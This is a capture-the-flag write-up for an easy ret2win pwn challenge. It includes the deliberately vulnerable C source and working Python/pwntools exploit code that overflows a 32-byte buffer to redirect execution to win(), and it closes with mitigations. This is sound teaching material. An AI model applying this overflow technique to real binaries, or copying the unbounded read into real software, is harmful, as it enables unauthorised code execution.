# 04 — BabyRet2Win (Pwn, Easy)

**Flag:** `shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}`

> "Return to sender" — we overwrite the function's **return address** so that when it finishes, it jumps to the `win()` function instead of going back to `main`.

---

## 1. The challenge

Source: `challenges/babyret_main.c`. There is a hidden `win()` function that prints the flag, and a vulnerable `vuln()` function:

```c
static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

static void vuln(void) {
    char name[32];
    printf("Name: ");
    read(0, name, 0x100);   // 256 bytes into a 32-byte buffer!
    puts("Bye.");
}

int main(void) {
    ...
    vuln();
    return 0;
}
```

## 2. The idea (explain it like a kid)

Think of a function as a little robot that, when it is done, follows an arrow on a piece of paper telling it **where to go next** (the return address). That piece of paper sits on the stack, just above the `name` buffer.

We can write 256 bytes into a 32-byte buffer. So we fill the buffer (32 bytes), then fill the saved data above it, and finally **re-draw the arrow** so that it points to `win()` instead of back to `main`.

When `vuln()` says "Bye" and finishes, it follows our fake arrow → lands in `win()` → prints the flag.

## 3. Finding the offsets

We need two numbers:

1. **Padding** = bytes from the start of `name` to the return address.
2. **Address of `win`** = where to point the arrow.

For a 32-byte buffer in this classic setup, the return address is 40 bytes in:

```
name[32]            → 32 bytes
saved RBP           → 8 bytes  (stack alignment)
return address      → at offset 40
```

We confirmed locally that `b'A'*40 + address` works. We also use a `ret` gadget (address `0x40101a`) for **stack alignment** (some glibc functions need the stack 16-byte aligned), then the address of `win` (`0x4011f6`).

## 4. Finding the addresses

Use `objdump` / `nm` on the binary:

```bash
nm chall | grep win          # → 00000000004011f6 <win>
objdump -d chall | grep -B2 ret   # find a 'ret' gadget e.g. 0x40101a
```

Addresses on the remote binary are the same if ASLR is off / the binary is non-PIE. If it is PIE, you would first leak a base address — but this "baby" version uses fixed addresses.

## 5. Step-by-step solution

### Step 1 — Local test with a fake flag

```bash
cd /workspace/babyret
printf 'shellmates{local_test_flag}\n' > flag.txt
```

### Step 2 — Build and send the payload

```python
import subprocess, struct
p = subprocess.Popen(['./chall'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
p.stdout.read(200)                       # eat the banner
payload  = b'A' * 40                     # 32 buffer + 8 saved RBP
payload += struct.pack('<Q', 0x40101a)   # ret gadget (stack alignment)
payload += struct.pack('<Q', 0x4011f6)   # address of win()
p.stdin.write(payload)
p.stdin.flush()
print(p.stdout.read().decode())          # → shellmates{local_test_flag}
```

### Step 3 — Against the remote

```python
from pwn import remote, p64
r = remote('<host>', <port>)
r.recvuntil(b'Name: ')
r.send(b'A'*40 + p64(0x40101a) + p64(0x4011f6))
print(r.recvall().decode())
```

## 6. Why it works (under the hood)

When a function is called, the CPU pushes the address of the next instruction in `main` onto the stack. That is the **return address**. `read()` lets us write past `name`, over the saved RBP and onto that return address. On `ret`, the CPU pops our value into the instruction pointer and jumps there. `win()` opens `flag.txt` and writes it out.

## 7. Complete workflow

1. Read source → find the overflow (`read(0, name, 0x100)`).
2. Find the flag-printing function (`win`) and its address (`nm`/`objdump`).
3. Compute padding to the return address (buffer size + saved RBP = 32 + 8 = 40).
4. Build payload: `padding + [ret gadget] + win_address`.
5. Test locally with a fake flag, then run remotely.

## 8. Lesson learned

- The return address lives on the stack and can be overwritten by an overflow.
- `ret` gadget is often needed for stack alignment when calling glibc functions.
- Fix: never read more than the buffer size; compile with stack canaries (`-fstack-protector`) and PIE.
